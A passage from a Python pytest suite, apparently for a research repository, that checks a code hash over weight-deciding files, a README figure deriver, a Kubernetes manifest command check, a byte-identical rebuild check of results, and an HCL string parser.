    # SIGINT is not handled. It raises KeyboardInterrupt, which is an
    # exception, so the `finally` below runs for it, and a handler would
    # convert Ctrl-C into a hard death that pytest cannot report and that
    # runs no teardown at all. The signals worth catching are the ones that
    # are not exceptions.
    previous = {}
    for sig in (signal.SIGTERM, signal.SIGHUP):
        try:
            previous[sig] = signal.signal(sig, restore_and_reraise)
        except (ValueError, OSError):
            # Not the main thread. The `finally` is still there; this layer
            # adds to it and does not replace it.
            pass
    try:
        path.write_bytes(original + appended)
        yield
    finally:
        for sig, handler in previous.items():
            signal.signal(sig, handler)
        path.write_bytes(original)


def test_the_code_hash_covers_every_file_that_decides_the_weights():
    """The docstring says a real hash of the code that decides the weights.

    Dropping a file from that set changes no published figure, breaks no
    test, and leaves every lineage record's code hash unchanged, so M3's code
    link goes blind to the file that plants the regression while the drift
    table still reads 3 of 3. The table stays green because M3 simulates a
    moved link with a literal hash rather than by editing code.

    Asserting the tuple would pass on any tuple. This edits each file in turn
    and requires the hash to move, and requires it to move for a file that is
    NOT in the set to stay put, so the set is pinned from both sides.
    """
    root = pathlib.Path(__file__).resolve().parent.parent
    before = common.code_sha()
    assert set(common.CODE_FILES) == {"trainer/model.py",
                                      "generator/scenes.py",
                                      "experiments/common.py"}

    # The file holding the seeds must be one of them, asked of the tree
    # rather than of this list. TRAIN_SEED and TEST_SEED decide which dataset
    # the weights are fitted to and scored on, so the module that defines them
    # decides the weights as surely as the trainer does. Editing each listed
    # file proves the LIST is covered; this proves the list is not MISSING the
    # place a deciding constant actually lives. The negative case is
    # monitor/detector.py, which decides nothing.
    seed_home = pathlib.Path(
        common.__file__).resolve().relative_to(root).as_posix()
    assert seed_home in common.CODE_FILES, (
        "TRAIN_SEED and TEST_SEED decide which dataset the weights are fitted "
        "to and they live in %s, which the code hash does not cover, so a "
        "change to them moves every weight and leaves the code link still" %
        seed_home)

    for rel in common.CODE_FILES:
        with _edited_in_place(root / rel, b"\n# touched by a test\n"):
            assert common.code_sha() != before, (
                "%s decides the weights and the code hash does not cover it"
                % rel)
    assert common.code_sha() == before, "the fixture did not restore the tree"

    outside = root / "monitor" / "detector.py"
    with _edited_in_place(outside, b"\n# touched by a test\n"):
        assert common.code_sha() == before, (
            "the code hash moves on a file that does not decide the weights, "
            "so it is not the set the docstring describes")


# --- the checkers run on their green path --------------------------------
# `check_readme_numbers.cell`, `.yes` and `check_k8s_commands.resolves` can
# each return a constant without the suite noticing. The checkers notice
# (both scripts exit 1 under those constants) and CI runs them as their own
# steps, but nothing else drives either checker's success path from the
# suite. These three tests are that drive.


def test_the_deriver_reports_no_problem_against_the_shipped_tree():
    """The deriver's GREEN path, which every other deriver test avoids.

    Its siblings all doctor something and require a non-zero exit, which pins
    the failure paths and leaves the success path unentered. A rendering
    helper returning a constant, `yes()` always "yes", `cell()` always "yes",
    would leave the suite green while the deriver itself, run by hand or by
    CI, exited 1.

    It asserts the sentence and not only the exit. A main() that returned
    before checking anything also raises no SystemExit, so an exit code alone
    would be satisfied by a deriver that did nothing at all. And README's
    verify block shows, under its check_readme_numbers.py command, exactly
    what the deriver prints.
    """
    mod = _load_script("check_readme_numbers")
    import io, contextlib
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        mod.main()          # no SystemExit: any problem raises one
    out = buf.getvalue()
    assert "every derived figure is anchored exactly once in the document that publishes it" in out, (
        "the deriver did not reach its own final sentence: %r" % (out[-400:],))
    assert "results/ agrees with its own rows" in out, (
        "the deriver never ran the consistency pass: %r" % (out[-400:],))
    readme = (pathlib.Path(__file__).resolve().parent.parent / "README.md").read_text()
    command = "$ python3 scripts/check_readme_numbers.py\n"
    assert readme.count(command) == 1, "README's verify block names the deriver once"
    shown = readme.split(command, 1)[1].split("\n```", 1)[0] + "\n"
    assert shown == out, ("README shows %r under the deriver's command and it prints %r" % (shown, out))


def test_the_k8s_command_check_reports_no_problem_against_the_shipped_tree():
    """The same for the manifest command check, and for the same reason.

    `resolves()` returning True makes every declared-unimplemented module "now
    exist" and the script exit 1. The test beside this one re-implements the
    rule and does not run the check, and a re-implementation cannot see a
    constant in the original.
    """
    mod = _load_script("check_k8s_commands")
    import io, contextlib
    buf = io.StringIO()
    with contextlib.redirect_stdout(buf):
        mod.main()
    out = buf.getvalue()
    assert "resolve to code in this repository" in out, (
        "the check did not reach its own final sentence: %r" % (out[-400:],))
    named = {m for path in mod.manifests() for m in mod.modules(path.read_text())}
    expected = ("%d of the %d module name(s) the manifests' commands give resolve to code in "
                "this repository, and %d are declared unimplemented"
                % (sum(mod.resolves(m) for m in named), len(named), len(named & mod.UNIMPLEMENTED)))
    assert expected in " ".join(out.split()), (expected, out[-400:])
    assert len(named) == 4 and not any(mod.resolves(m) for m in named), named


def test_resolves_answers_the_tree_rather_than_a_constant():
    """`resolves()` asked about a module that IS here and one that is not.

    The two tests above cannot pin the FALSY direction: every module the
    manifests name is declared unimplemented today, so `resolves() -> False`
    agrees with the tree by accident and the script stays green. This asks
    the function directly, with a module this repository really does contain,
    so both answers have to be the function's own.
    """
    mod = _load_script("check_k8s_commands")
    assert mod.resolves("registry.store"), (
        "resolves() denied a module that is in this repository, so it is not "
        "reading the tree")
    assert not mod.resolves("registry.no_such_module_exists_here"), (
        "resolves() affirmed a module that is not in this repository")
    assert not mod.resolves("experiments"), "a package with no __main__.py runs nothing"


# --- the checkers --------------------------------------------------------
def _deriver():
    """The figure deriver, loaded as a module so its rule can be exercised."""
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "check_readme", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "check_readme_numbers.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def test_the_largest_ratio_the_deriver_reports_reads_every_m1_sweep(
        monkeypatch):
    """"The largest ratio anywhere" reads every sweep M1 publishes.

    A ratio from any of M1's sweeps that exceeds the others must become the
    figure the deriver compares with the README, the poll-interval sweep's
    included.
    """
    mod = _deriver()
    real = mod.load
    for sweep in ("fleet_size_sweep", "fleet_size_sweep_second_seed",
                  "severity_sweep", "poll_interval_sweep"):
        def load(name, sweep=sweep):
            out = real(name)
            if name == "m1_rollback.json":
                row = next(r for r in out[sweep] if r.get("ratio") is not None)
                row["ratio"] = 77.25
            return out
        monkeypatch.setattr(mod, "load", load)
        got = dict((name, value) for name, value, *_ in mod.figures())
        assert got["P1 the largest ratio measured anywhere"] == "77.25", sweep
        assert got["P1 verdict"] == "CONFIRMED", sweep


def test_the_deriver_requires_a_figure_exactly_once_and_not_at_least_once():
    """The rule the deriver's own sentence claims, checked from outside it.

    Changing `n != 1` to `n < 1` would leave the deriver printing "anchored
    in the README exactly once" while accepting a figure that appeared twice.
    The deriver self-tests that rule, but a self-test lives in the file it
    defends and the one edit that weakens the rule can weaken its test. This
    assertion lives somewhere else.
    """
    mod = _deriver()
    label, value, anchor = next(iter(mod.figures()))
    once = anchor.replace("{}", str(value)).replace("\\", "")
    assert mod.matches(once, anchor, value) == 1, (
        "the synthetic text does not match, so this test proves nothing")
    assert mod.anchored_once(once, anchor, value)
    assert not mod.anchored_once(once + " " + once, anchor, value), (
        "two occurrences accepted: the rule is at-least-once, not exactly-once")
    assert not mod.anchored_once("nothing here", anchor, value)
    assert mod.rule_self_test() == [], (
        "the deriver's own rule self-test is failing: %s"
        % mod.rule_self_test())


def test_the_deriver_exits_non_zero_when_a_figure_is_anchored_twice(tmp_path,
                                                                    capsys):
    """Through main(), because the rule and the exit code are different
    things.

    The test above pins the predicate. This one doctors a README, points the
    deriver at it and requires a non-zero exit, so a rule that is correct but
    never consulted still fails here.
    """
    mod = _deriver()
    text = mod.README.read_text()
    label, value, anchor = next(iter(mod.figures()))
    line = anchor.replace("{}", str(value)).replace("\\", "")
    assert line in text, "the anchor does not appear literally in the README"

    doctored = tmp_path / "README.md"
    doctored.write_text(text.replace(line, line + "\n" + line, 1))
    mod.README = doctored
    with pytest.raises(SystemExit) as excinfo:
        mod.main()
    assert excinfo.value.code != 0, (
        "the deriver accepted a README carrying a figure twice")
    # For the right reason. main() has four distinct non-zero exits: results
    # disagreeing with themselves, two figures guarding the same words, and
    # an anchor that cannot fail, so a bare `code != 0` is satisfied by a
    # deriver that never applied the exactly-once rule at all.
    out = capsys.readouterr().out
    assert "anchored more than once" in out, (
        "it exited non-zero, but not because the figure was anchored twice")
    # It names which figure, with the count it actually found. A report
    # that says only "some figure" cannot be told from one that lost track of
    # which figure it was reading.
    assert "%s" % label in out and "2 matches" in out, (
        "the report does not name the doctored figure and its match count")


# --- the rebuild check ---------------------------------------------------
#
# scripts/run_all.py --check is the only thing tying all the published figures
# to the code that produces them. One token changed in its comparison,
# `was.read_bytes() != was.read_bytes()`, would make it compare a file with
# itself, report that everything rebuilds byte-identically, and exit 0
# forever. The mutation suite patches run_all.main and never check, so these
# tests drive check().
def _run_all():
    """scripts/run_all.py, loaded as a module so check() can be called."""
    import importlib.util
    spec = importlib.util.spec_from_file_location(
        "run_all", pathlib.Path(__file__).resolve().parent.parent
        / "scripts" / "run_all.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


def _shipped_payloads(root):
    """The results as they ship, parsed. They round-trip byte-identically."""
    return [(path.name, json.loads(path.read_text()))
            for path in sorted((root / "results").glob("*.json"))]


def _shipped_result_names():
    """The result files there ARE, read at collection time.

    The case list is read from the directory rather than counted by hand. A
    literal `range(N)` beside a `len(payloads) == N` guard is correct and
    fails loudly, but the repair it demands is a hand-edited number in two
    places, once per result file this repository ever gains. Reading the
    directory means a new result is guarded by the test that exists rather
    than by the one somebody remembers to widen.
    """
    return [p.name for p in sorted(
        (pathlib.Path(__file__).resolve().parent.parent
         / "results").glob("*.json"))]


def test_the_rebuild_check_passes_when_nothing_moved(monkeypatch, capsys):
    """The clean half, without which the failing half could pass on anything;
    and README's verify block shows, under its run_all.py command, exactly
    what that command prints, the scratch folder's number aside."""
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    monkeypatch.setattr(mod, "compute", lambda: _shipped_payloads(root))
    mod.check()
    out = capsys.readouterr().out
    assert "rebuilds byte-identically" in out, (
        "the rebuild check does not accept results that did not move")
    readme = (root / "README.md").read_text()
    command = "$ PYTHONPATH=. python3 scripts/run_all.py --check\n"
    assert readme.count(command) == 1, "README's verify block names run_all.py --check once"
    shown = readme.split(command, 1)[1].split("\n\n", 1)[0] + "\n"
    printed = re.sub(r"\.results_rebuild-\d+/", ".results_rebuild-1/", out)
    assert shown == printed, ("README shows %r under run_all.py --check and it prints %r"
                              % (shown, printed))


def test_the_rebuild_check_refuses_a_shipped_file_or_folder_it_does_not_write(monkeypatch, capsys, tmp_path):
    """A results/ holding a file or a folder beside the JSON the rebuild
    writes is not "rebuilt byte-identically": each is named and refused, and
    the same results/ without it passes."""
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    monkeypatch.setattr(mod, "compute", lambda: _shipped_payloads(root))
    for extra in ("notes.txt", "m1_rollback.json.bak", "kept"):
        shipped = tmp_path / extra.replace(".", "_") / "results"
        shipped.mkdir(parents=True)
        for path in (root / "results").glob("*.json"):
            (shipped / path.name).write_bytes(path.read_bytes())
        monkeypatch.setattr(mod.common, "RESULTS", shipped)
        mod.check()
        assert "rebuilds byte-identically" in capsys.readouterr().out, extra
        if extra == "kept":
            (shipped / extra).mkdir()
        else:
            (shipped / extra).write_text("x\n")
        with pytest.raises(SystemExit):
            mod.check()
        out = capsys.readouterr().out
        assert "%s is shipped and the rebuild does not produce it" % extra in out, out
        assert "rebuilds byte-identically" not in out, out


@pytest.mark.parametrize("name", _shipped_result_names())
def test_the_rebuild_check_notices_a_result_that_moved(name, monkeypatch,
                                                       capsys):
    """And the half that matters: one changed byte must be refused.

    Parametrized over every result file, not just the first. A comparison
    loop truncated to `sorted(scratch.glob("*.json"))[:1]` compares
    m1_rollback.json, alphabetically first, and nothing else, leaving the
    other results unguarded. A test that always corrupts the same element
    cannot tell a loop from its first iteration.
    """
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    payloads = _shipped_payloads(root)
    which = [n for n, _ in payloads].index(name)

    def moved():
        out = list(payloads)
        _, payload = out[which]
        doctored = json.loads(json.dumps(payload))
        doctored["__moved_for_this_test__"] = True
        out[which] = (name, doctored)
        return out

    monkeypatch.setattr(mod, "compute", moved)
    with pytest.raises(SystemExit) as excinfo:
        mod.check()
    assert excinfo.value.code != 0, (
        "the rebuild check accepted a moved %s, so every figure derived from "
        "it rests on nothing" % payloads[which][0])
    out = capsys.readouterr().out
    assert "DO NOT FOLLOW" in out, (
        "it exited for some other reason, so this pins the wrong thing")
    assert payloads[which][0] in out, (
        "it refused the rebuild without naming %s, so it may be objecting to "
        "a different file" % payloads[which][0])

    # One figure or word changed in its last character leaves the file the
    # same length, so a comparison of lengths, or of anything short of every
    # byte, passes it.
    def one_character():
        out = list(payloads)
        _, payload = out[which]
        doctored = json.loads(json.dumps(payload))
        changed = []

        def bump(node):
            items = (node.items() if isinstance(node, dict)
                     else enumerate(node) if isinstance(node, list) else ())
            for key, value in items:
                if changed:
                    return
                if type(value) is int and value >= 0:
                    node[key] = value - 1 if value % 10 else value + 1
                    changed.append((value, node[key]))
                elif type(value) is str and value[-1:].isalpha():
                    node[key] = value[:-1] + ("b" if value[-1] == "a" else "a")
                    changed.append((value, node[key]))
                else:
                    bump(value)

        bump(doctored)
        assert changed, "%s holds no number or word to change" % name
        was, now = changed[0]
        assert len(str(was)) == len(str(now))
        out[which] = (name, doctored)
        return out

    monkeypatch.setattr(mod, "compute", one_character)
    with pytest.raises(SystemExit) as excinfo:
        mod.check()
    assert excinfo.value.code != 0, (
        "the rebuild check accepted %s with one figure changed at the same "
        "length, so it compares less than every byte" % name)
    out = capsys.readouterr().out
    assert "DO NOT FOLLOW" in out and name in out


def test_every_result_file_is_a_case_of_the_rebuild_check():
    """The parametrization reads a directory, and a directory read that
    matched nothing would collect zero cases and report as a clean green
    line, a diagnostic that fails reassuringly.

    The names are compared against what the runner actually writes. A
    result the runner produces and the glob does not see is a result nothing
    is checking.
    """
    mod = _run_all()
    src = pathlib.Path(mod.__file__).read_text()
    written = sorted(set(re.findall(r'"(m\d_[a-z_]+\.json)"', src)))
    assert written, "run_all.py names no result files at all"
    assert _shipped_result_names() == written, (
        "the rebuild check is parametrized over %r and the runner writes %r"
        % (_shipped_result_names(), written))


def test_the_rebuild_check_leaves_no_scratch_tree_behind(monkeypatch, capsys):
    """It writes beside results/, so a leftover would be read as shipped.

    The Name is unique per run, so this looks for any of them. Concurrent
    checks sharing one fixed directory would let the first to finish delete
    it underneath the second, which would report a shipped result as
    drifted, a false staleness verdict from the gate that exists to detect
    staleness. A test naming a fixed path would never fire on a unique name.
    """
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    monkeypatch.setattr(mod, "compute", lambda: _shipped_payloads(root))
    # What this call left, not what was lying around before it. A tree leaked
    # by something else, an interrupted experiment at a shell, a killed run,
    # would otherwise fail this test for a reason that has nothing to do with
    # `check()`. The question is whether THIS call cleans up after itself.
    before = {p.name for p in root.glob(".results_rebuild*")}
    mod.check()
    after = {p.name for p in root.glob(".results_rebuild*")}
    assert not (after - before), (
        "this run left a scratch tree behind: %r" % (sorted(after - before),))
    # A refused rebuild cleans up too, and names a result the tree does not ship.
    monkeypatch.setattr(mod, "compute", lambda: _shipped_payloads(root) + [("extra.json", {"a": 1})])
    with pytest.raises(SystemExit) as stop:
        mod.check()
    assert stop.value.code == 1
    assert "extra.json is not in results/ at all" in capsys.readouterr().out
    after = {p.name for p in root.glob(".results_rebuild*")}
    assert not (after - before), (
        "a refused run left a scratch tree behind: %r" % (sorted(after - before),))
    if before:
        print("NOTE: %d scratch tree(s) were already here before this test: %r"
              % (len(before), sorted(before)))


def test_two_rebuild_checks_do_not_share_a_scratch_directory(monkeypatch):
    """Two rebuild checks do not collide on a scratch directory.

    Two of these running at once, a terminal and a review agent, sharing one
    path inside the repository would let whichever finished first remove it
    in its `finally` while the other was still comparing, and the other
    would then print

        The shipped results do not follow from this code:
          m3_lineage.json differs from the shipped file

    about a file that regenerates byte-identically.

    This pins that the directory is chosen per run, not that two real runs
    interleave, because a test that forked two four-minute rebuilds would
    never be run. It captures the path `check()` actually writes to and
    requires two calls to differ.
    """
    mod = _run_all()
    root = pathlib.Path(__file__).resolve().parent.parent
    seen = []

    real_write = mod.write

    def spy(name, payload):
        seen.append(pathlib.Path(mod.common.RESULTS).name)
        return real_write(name, payload)

    monkeypatch.setattr(mod, "compute", lambda: _shipped_payloads(root))
    monkeypatch.setattr(mod, "write", spy)
    mod.check()
    mod.check()
    assert seen, "check() wrote nothing, so this pins nothing"
    assert len(set(seen)) == 2, (
        "both runs wrote into the same scratch directory %r, so two of them "
        "at once would delete each other's evidence" % (sorted(set(seen)),))
    # Another process's directory: a name this run reaches is already taken
    # on disk, so this run must take a later one and leave that one alone.
    # The first free name is used, as a directory another run left behind
    # may hold the next one already.
    k = mod._REBUILD_SEQ + 1
    while (root / (".results_rebuild-%d" % k)).exists():
        k += 1
    taken = root / (".results_rebuild-%d" % k)
    taken.mkdir()
    try:
        mod.check()
        assert seen[-1] != taken.name and taken.is_dir(), (seen[-1], taken.name)
    finally:
        taken.rmdir()


# --- the three deriver passes that decide whether the rule is reached ----
#
# The exactly-once rule and its exit code are pinned. The three passes that
# run before it, the figure enumeration, the wrong-value self-test and the
# consistency pass, could each be replaced with `return []` while every gate
# stayed green. A deriver that silently stops deriving is this repository's
# whole argument failing without a sign, so each pass is pinned twice, once
# for doing its job and once for being consulted, which is the pair the
# exactly-once rule has.
def test_the_deriver_checks_every_figure_the_readme_says_it_does():
    """The size of the enumeration, published and checked.

    figures() could lose an entry and the deriver would print a smaller count
    and exit 0, leaving the README cell that entry guarded free to say
    anything. The number is published, so a fall in it is noticed.
    """
    mod = _deriver()
    published = re.search(r"re-derives (\d+) of the figures", mod.README.read_text())
    assert published, (
        "the README no longer says how many figures the deriver checks, so "
        "the enumeration is unpinned again")
    figures = list(mod.figures())
    assert len(figures) == int(published.group(1)), (
        "the README says the deriver checks %s figures and it enumerates %d"
        % (published.group(1), len(figures)))
    # The count alone is not coverage. Replacing one entry with a duplicate of
    # another keeps the count and leaves the sentence the replaced entry
    # guarded checked by nothing, after which that sentence can say anything.
    # Two figures may share an ANCHOR: the fleet-size sweep table is written
    # once with {} standing for the whole row set, and a second seed fills the
    # same shape with different numbers. What may not repeat is a label, or an
    # anchor paired with the same value, because either means one sentence is
    # being checked twice while another is checked by nothing.
    labels = [label for label, _, _ in figures]
    pairs = [(anchor, value) for _, value, anchor in figures]
    for kind, seen in (("label", labels), ("anchor and value", pairs)):
        duplicates = sorted({x for x in seen if seen.count(x) > 1})
        assert not duplicates, (
            "two figures share a %s, so one README sentence is guarded twice "
            "and another is guarded by nothing: %s"
            % (kind, [str(d)[:60] for d in duplicates]))


def _one_weak_anchor(mod):
    """The real enumeration with one anchor appended that cannot fail.

    The weak anchor is appended and does not replace the real ones.
    rule_self_test() runs before self_test() and builds its synthetic text
    from the first figure, so replacing that one with a weakened anchor stops
    the run a pass early and pins the wrong thing. Leaving the real figures in
    front and adding the weak one at the end reaches self_test with everything
    before it still healthy.

    Read once and returned as a fixed list, because reading it lazily would
    call the very figures() this replaces.
    """
    weakened = list(mod.figures())
    label, value, _ = weakened[0]
    weakened.append((label + " (weakened)", value,
                     r"\| Total \| (?:\d+|{}) \|"))
    return lambda: weakened


def test_the_deriver_reports_an_anchor_that_cannot_fail(monkeypatch):
    """self_test must notice an anchor that matches whatever the JSON says."""
    mod = _deriver()
    text = re.sub(r"\s+", " ", mod.README.read_text())
    assert mod.self_test(text) == [], (
        "an anchor in the shipped tree already cannot fail")
    monkeypatch.setattr(mod, "figures", _one_weak_anchor(mod))
    weak = mod.self_test(text)
    assert weak, (
        "the wrong-value pass accepts an anchor that matches any number, so "
        "it is not testing the anchors at all")


def test_the_deriver_reports_a_readme_holding_its_wrong_value_as_a_wrong_figure(monkeypatch, tmp_path):
    """A README carrying exactly the self-test's wrong value is a wrong figure:
    the anchor matches that value and not the true one, so it is not weak.
    A figure whose true sentence is only in the other document, while its own
    document states another value, is reported as not anchored in its own."""
    mod = _deriver()
    label, value, anchor = next(iter(mod.figures()))
    bad = mod.wrong(str(value))
    text = anchor.replace("{}", bad).replace("\\", "")
    assert re.findall(anchor.replace("{}", re.escape(bad)), text)
    monkeypatch.setattr(mod, "figures", lambda: [(label, value, anchor)])
    assert mod.self_test(text) == [], (
        "a README holding the wrong value is reported as an anchor that "
        "cannot fail, which names the wrong defect")
    assert mod.matches(text, anchor, value) == 0
    # The true sentence and a wrong copy beside it: still a wrong figure.
    both = anchor.replace("{}", str(value)).replace("\\", "") + " " + text
    assert mod.self_test(both) == [], (
        "a README holding a wrong copy beside the true sentence is reported "
        "as an anchor that cannot fail")
    assert mod.matches(both, anchor, value) == 1
    # The figure check is what reports both texts, naming the wrong value.
    true = anchor.replace("{}", str(value)).replace("\\", "")
    assert mod.figure_problems(true) == []
    for wrong_text in (text, both):
        assert mod.figure_problems(wrong_text) == [
            (label, value, "holds %r" % bad)], (
            "a README holding the self-test's wrong value passes the figure "
            "check, so nothing reports it")
    # The true sentence in CLAIMS.md and another value in the README's own
    # sentence: the figure is the README's, so it is reported there.
    assert label not in mod.CLAIMS_FIGURES
    other = anchor.replace("{}", str(value) + "0").replace("\\", "")
    assert mod.home_problems(true, "") == []
    assert mod.home_problems(other, true) == [
        (label, value, "not anchored once in README.md")]
    assert mod.figure_problems(other + " " + true) == []
    claimed = next(f for f in _deriver().figures() if f[0] in mod.CLAIMS_FIGURES)
    monkeypatch.setattr(mod, "figures", lambda: [claimed])
    in_claims = claimed[2].replace("{}", str(claimed[1])).replace("\\", "")
    assert mod.home_problems("", in_claims) == []
    assert mod.home_problems(in_claims, "") == [
        (claimed[0], claimed[1], "not anchored once in CLAIMS.md")]
    # The deriver itself, on the shipped README with one sentence's figure
    # changed and the true sentence added to CLAIMS.md, exits non-zero.
    real = _deriver()
    readme, claims = tmp_path / "README.md", tmp_path / "CLAIMS.md"
    shipped = real.README.read_text()
    assert shipped.count("about two link latencies") == 1
    readme.write_text(shipped.replace("about two link latencies", "about nine link latencies"))
    claims.write_text(real.CLAIMS.read_text() + "\nthe relapse lasts at most about two link latencies\n")
    monkeypatch.setattr(real, "README", readme)
    monkeypatch.setattr(real, "CLAIMS", claims)
    import io, contextlib
    with contextlib.redirect_stdout(io.StringIO()) as out, pytest.raises(SystemExit) as stop:
        real.main()
    assert stop.value.code == 1 and "not anchored once in README.md" in out.getvalue(), out.getvalue()[-300:]


def test_the_deriver_says_all_twelve_only_when_every_fleet_caught_every_trial(monkeypatch):
    """"All twelve trials" at 0.30 is read off the rows: one fleet missing one
    trial turns the figure into a value no README sentence carries."""
    mod = _deriver()
    real = mod.load

    def load(name):
        data = real(name)
        if name == "m2_monitoring.json":
            row = next(r for r in data["rows"] if r["corrupt_fraction"] == 0.30)
            row["alerts"] = row["trials"] - 1
        return data
    label = "M2 trials at 0.30, every fleet catching each one"
    assert dict((l, v) for l, v, _ in mod.figures())[label] == "twelve"
    monkeypatch.setattr(mod, "load", load)
    assert dict((l, v) for l, v, _ in mod.figures())[label] == "not every fleet"


def test_the_deriver_exits_non_zero_when_an_anchor_cannot_fail(monkeypatch,
                                                              capsys):
    """And main must consult it. A correct pass never called is not a check."""
    mod = _deriver()
    monkeypatch.setattr(mod, "figures", _one_weak_anchor(mod))
    with pytest.raises(SystemExit) as excinfo:
        mod.main()
    assert excinfo.value.code != 0, (
        "the deriver accepted an anchor that cannot fail")
    out = capsys.readouterr().out
    assert "ANCHORS THAT CANNOT FAIL" in out, (
        "it exited for some other reason, so this pins the wrong thing")
    # The same trap as its sibling above: without the exit, `main()` reaches
    # the anchoring pass and exits there instead.
    assert "NOT ANCHORED IN THE PROSE" not in out, (
        "the deriver carried on past the weak anchor and exited at the "
        "anchoring pass instead, so this test is satisfied by an exit it does "
        "not name")


def test_the_deriver_skips_an_unmeasured_fleet_size_row(monkeypatch):
    """An M1 sweep row with no measurement is one the rebuild may publish,
    and the consistency pass skips it and does not compare None."""
    mod = _deriver()
    real = mod.load

    def unmeasured(name):
        payload = json.loads(json.dumps(real(name)))
        if name == "m1_rollback.json":
            row = payload["fleet_size_sweep"][0]
            row.update(detect=None, converge=None, ratio=None,
                       detect_dominates=None,
                       unmeasured="no alert fired within the horizon")
        return payload
    monkeypatch.setattr(mod, "load", unmeasured)
    assert isinstance(mod.consistency_problems(), list)


def _results_that_disagree(mod):
    """load(), with one M5 summary field no README anchor reads moved by one."""
    real = mod.load

    def tampered(name):
        payload = json.loads(json.dumps(real(name)))
        if name == "m5_governance.json":
            payload["summary"]["of_those_audit_recorded"] -= 1
        return payload
    return tampered


def test_the_deriver_reports_a_summary_its_own_rows_do_not_support(monkeypatch):
    """consistency_problems must notice a summary that its rows contradict.

    The field moved here is one no README anchor covers, which is the case
    this pass exists for: the reader sees the summary, and every anchored
    figure stays right while it is wrong.
    """
    mod = _deriver()
    assert mod.consistency_problems() == [], (
        "results/ already disagrees with its own rows")
    monkeypatch.setattr(mod, "load", _results_that_disagree(mod))
    bad = mod.consistency_problems()
    assert bad, (
        "a summary field was moved away from its rows and the consistency "
        "pass reported nothing, so it cross-derives nothing")


def test_the_deriver_recomputes_each_summary_a_readme_figure_is_read_from(
        monkeypatch):
    """Each summary field below feeds a published figure; moved away from
    its rows, the consistency pass names it."""
    mod = _deriver()
    real = mod.load
    cases = [
        ("m2_monitoring.json", ("oracle_catch_rate_overall",), 0.1,
         "M2 oracle catch rate"),
        ("m2_monitoring.json", ("oracle_false_alarm_rate_overall",), 0.1,
         "M2 oracle false alarm rate"),
        ("m2_monitoring.json", ("thresholds_dominating_the_published_one",),
         [9.5], "M2 thresholds_dominating_the_published_one"),
        ("m6_canary.json", ("summary", "median_frames_in_cells_always_caught"),
         300, "M6 median_frames_in_cells_always_caught"),
        ("m6_canary.json",
         ("summary", "median_frames_in_cells_that_ever_escaped"), 300,
         "M6 median_frames_in_cells_that_ever_escaped"),
        ("m5_governance.json", ("summary", "interior_deletion_detected"),
         "1 of 3", "M5 interior_deletion_detected"),
        ("m5_governance.json", ("summary", "tail_deletion_detected"),
         "1 of 4", "M5 tail_deletion_detected"),
        ("m4_reproducibility.json", ("summary", "manifest_mismatch_rows"), 5,
         "M4 manifest_mismatch_rows counts the corrupted rows"),
        ("m6_canary.json", ("summary", "cells"), 87,
         "M6 cells is the number of rows"),
        ("m2_monitoring.json", ("trials_per_cell",), 1,
         "M2 trials_per_cell is every row's trials"),
    ]
    for name, path, value, label in cases:
        def tampered(n, name=name, path=path, value=value):
            payload = json.loads(json.dumps(real(n)))
            if n == name:
                node = payload
                for key in path[:-1]:
                    node = node[key]
                if isinstance(value, (int, float)) and not isinstance(
                        node[path[-1]], list):
                    node[path[-1]] = node[path[-1]] + value
                else:
                    node[path[-1]] = value
            return payload
        monkeypatch.setattr(mod, "load", tampered)
        bad = mod.consistency_problems()
        assert any(line.startswith(label + ":") for line in bad), (label, bad)


def test_an_hcl_string_ends_where_terraform_ends_it():
    """A quoted string ends at its own closing quote: "$${" and "%%{" are
    literal text, "${" and "%{" open code in which a quote starts a nested
    string. The comment blanker, the block reader and the locals reader all
    end a string there."""
    mod = _load_script("check_infra_claims")
    # A brace after a backslash inside a string is string text, and the block
    # reader skips a brace in each kind of comment.
    assert mod._string_braces_masked('a = "\\{" {') == 'a = "\\_" {'
    for comment in ("# }", "// }", "/* } */"):
        assert mod._hcl_blocks('output "a" {\n  %s\n  value = 1\n}\n' % comment, "output") == [
            ("a", "\n  %s\n  value = 1\n" % comment)], comment
    for text, end in (('"a" b', 3), ('"$${" b', 5), ('"%%{" b', 5),
                      ('"${"}"}" b', 8), ('"%{ if x == "/*" }y%{ endif }" b', 30),
                      ('"a\\"b" c', 6), ('"open', 5)):
        assert mod._string_end(text, 0) == end, (text, mod._string_end(text, 0))
    # A comment inside an interpolation is comment text: a quote in it opens
    # no string.
    for string in ('"${"x" /* " */ }"', '"${1 # "\n}"', '"${1 // "\n}"'):
        assert mod._string_end(string + " b", 0) == len(string), string
    with pytest.raises(ValueError, match="heredoc inside an interpolation"):
        mod._string_end('"${<<EOT\nx\nEOT\n}"', 0)
    # A brace inside such a comment closes no block.
    blocks = mod._hcl_blocks('output "o" {\n  d = "${1 /* } */}"\n  value = 1\n}\n', "output")
    assert len(blocks) == 1 and "value = 1" in blocks[0][1], blocks
    masked = mod._string_braces_masked('d = "${1 /* " */}" }')
    assert masked.count("}") == 1 and masked.endswith(" }"), masked
    inner = mod._inner_blocks('principals {\n  d = "${1 /* " */}"\n  type = "*"\n}\n', "principals")
    assert len(inner) == 1 and 'type = "*"' in inner[0], inner
    # A heredoc tag may hold a hyphen; the heredoc ends only at the whole tag.
    live = mod._without_hcl_comments('x = <<EOT-X\nEOT\n/*\nEOT-X\nkeep = 1\n# */\n')
    assert "keep = 1" in live, live
    # A commented-out line after a string holding "$${" stays a comment.
    blanked = mod._without_hcl_comments('n = "$${"\n/* public = true */\nx = 1\n')
    assert "public" not in blanked and "x = 1" in blanked, blanked
    # A "/*" inside a directive's operand opens no comment.
    live = mod._without_hcl_comments('n = "%{ if v == "/*" }y%{ endif }"\nkeep = 1\n# */\n')
    assert "keep = 1" in live, live
    # A brace inside a nested string closes no block and no locals body.
    blocks = mod._hcl_blocks('output "o" {\n  description = "${"}"}"\n  value = 1\n}\n', "output")
    assert blocks == [("o", '\n  description = "${"}"}"\n  value = 1\n')], blocks
    bodies = mod._locals_bodies('locals {\n  a = "${"}"}"\n  b = 2\n}\n')
